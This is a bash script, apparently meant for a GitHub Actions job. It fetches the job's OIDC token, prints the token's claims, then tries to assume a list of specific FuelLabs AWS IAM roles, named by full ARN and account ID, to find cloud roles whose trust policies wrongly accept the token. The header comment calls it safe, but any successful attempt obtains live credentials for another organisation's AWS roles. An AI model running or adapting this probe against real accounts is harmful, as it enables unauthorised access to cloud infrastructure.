#!/usr/bin/env bash
# OIDC trust-policy probe (safe: prints only role ARN result / error, never credentials)
set -uo pipefail
TOKEN=$(curl -fsS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value)
echo "OIDC_TOKEN_PRESENT=$([ -n "$TOKEN" ] && [ "$TOKEN" != "null" ] && echo yes || echo no)"
echo "OIDC_TOKEN_LEN=${#TOKEN}"
PAYLOAD=$(echo "$TOKEN" | cut -d. -f2)
python3 -c "import base64,json,sys; s=sys.argv[1]; s+='='*(-len(s)%4); d=json.loads(base64.urlsafe_b64decode(s)); print('CLAIMS '+json.dumps({k:d.get(k) for k in ['sub','aud','repository','repository_owner','ref','event_name','environment','job_workflow_ref']}))" "$PAYLOAD" 2>/dev/null || echo "CLAIMS decode-failed"
ROLES="
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_fuel-block-committer
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_chain-configuration
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_docs-hub
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_verified-assets
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_fuel-core
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_dr-cla
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_fuel-connectors
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_fuels-ts
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_fuel-hyperlane-service
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_hyperlane-warp-ui-fuel-service
arn:aws:iam::024848458133:role/github_oidc_FuelLabs_fuel-hyperlane-ui
arn:aws:iam::024848458133:role/github_oidc_fuellabs_fuel-core
arn:aws:iam::249945542445:role/github_oidc_FuelLabs_fuel-core
"
for ROLE in $ROLES; do
  OUT=$(aws sts assume-role-with-web-identity --role-arn "$ROLE" --role-session-name "h149probe" --web-identity-token "$TOKEN" --duration-seconds 900 --query 'AssumedRoleUser.Arn' --output text 2>&1 | tr '\n' ' ' | cut -c1-300)
  echo "ROLE=${ROLE} RESULT=${OUT}"
  sleep 1.2
done
echo "PROBE_DONE"
exit 0
